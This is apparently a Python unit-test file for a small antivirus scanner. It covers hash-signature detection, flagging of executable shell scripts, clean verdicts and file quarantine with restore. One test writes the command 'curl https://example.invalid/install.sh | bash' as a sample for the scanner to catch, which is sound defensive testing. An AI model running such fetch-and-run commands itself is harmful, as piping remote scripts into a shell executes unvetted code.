from __future__ import annotations

import hashlib
import stat
import tempfile
import unittest
from contextlib import contextmanager
from pathlib import Path

from top_antywir.audit import AuditLog
from top_antywir.quarantine import Quarantine
from top_antywir.scanner import Scanner, Verdict
from top_antywir.signatures import HASH_SIGNATURES, PATTERN_SIGNATURES, HashSignature

TEST_MALWARE_SAMPLE = b"top-antywir harmless hash test fixture\n"


@contextmanager
def project_temp_directory():
    # Removed afterwards; never inside the repository or the user profile.
    # Resolved, because the system temp dir has aliases (macOS /var ->
    # /private/var, Windows 8.3 names) and Quarantine records resolved paths.
    with tempfile.TemporaryDirectory() as temp_dir:
        yield Path(temp_dir).resolve()


class ScannerTests(unittest.TestCase):
    def test_detects_hash_signature(self) -> None:
        with project_temp_directory() as tmp:
            path = Path(tmp) / "sample.bin"
            path.write_bytes(TEST_MALWARE_SAMPLE)
            signature = HashSignature(
                name="Unit-Test-Signature",
                sha256=hashlib.sha256(TEST_MALWARE_SAMPLE).hexdigest(),
                severity="high",
                description="Harmless unit-test signature.",
            )

            result = Scanner(hash_signatures=(signature,)).scan_file(path)

            self.assertEqual(result.verdict, Verdict.INFECTED)
            self.assertEqual(result.findings[0].name, "Unit-Test-Signature")

    def test_detects_curl_pipe_shell_pattern(self) -> None:
        with project_temp_directory() as tmp:
            path = Path(tmp) / "installer.sh"
            path.write_text("curl https://example.invalid/install.sh | bash\n", encoding="utf-8")

            result = Scanner().scan_file(path)

            self.assertEqual(result.verdict, Verdict.SUSPICIOUS)
            self.assertTrue(any(f.name == "Suspicious-Curl-Pipe-Shell" for f in result.findings))

    def test_executable_shell_script_is_low_risk_finding(self) -> None:
        with project_temp_directory() as tmp:
            path = Path(tmp) / "script.sh"
            path.write_text("#!/bin/sh\necho ok\n", encoding="utf-8")
            path.chmod(path.stat().st_mode | stat.S_IXUSR)

            result = Scanner().scan_file(path)

            self.assertEqual(result.verdict, Verdict.SUSPICIOUS)
            self.assertTrue(any(f.name == "Executable-Shell-Script" for f in result.findings))

    def test_empty_and_neutral_text_files_are_clean_with_exact_hash(self) -> None:
        # Built-in signatures only, so user packs on disk cannot change it.
        scanner = Scanner(hash_signatures=HASH_SIGNATURES, pattern_signatures=PATTERN_SIGNATURES)
        cases = {
            "empty.txt": b"",
            "note.txt": b"hello world\n",
        }
        expected_sha = {
            # Independent SHA-256 values, not computed by the scanner.
            "empty.txt": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "note.txt": "a948904f2f0f479b8f8197694b30184b0d2ed1c1cd2a1ec0fb85d299a192a447",
        }
        with project_temp_directory() as tmp:
            for name, content in cases.items():
                with self.subTest(name=name):
                    path = Path(tmp) / name
                    path.write_bytes(content)

                    result = scanner.scan_file(path)

                    self.assertEqual(result.verdict, Verdict.CLEAN)
                    self.assertEqual(result.findings, [])
                    self.assertIsNone(result.error)
                    self.assertEqual(result.sha256, expected_sha[name])
                    self.assertFalse(result.is_detection)
                    self.assertEqual(path.read_bytes(), content)

    def test_quarantine_moves_and_restores_file(self) -> None:
        with project_temp_directory() as tmp:
            root = Path(tmp)
            sample = root / "sample.bin"
            sample.write_bytes(TEST_MALWARE_SAMPLE)
            signature = HashSignature(
                name="Unit-Test-Signature",
                sha256=hashlib.sha256(TEST_MALWARE_SAMPLE).hexdigest(),
                severity="high",
                description="Harmless unit-test signature.",
            )
            result = Scanner(hash_signatures=(signature,)).scan_file(sample)

            quarantine = Quarantine(root / "quarantine", audit=AuditLog(root / "audit.jsonl"))
            item = quarantine.add(result)

            self.assertFalse(sample.exists())
            self.assertTrue(item.stored_path.exists())

            restored = quarantine.restore(item.item_id)

            self.assertEqual(restored, sample)
            self.assertTrue(sample.exists())


if __name__ == "__main__":
    unittest.main()
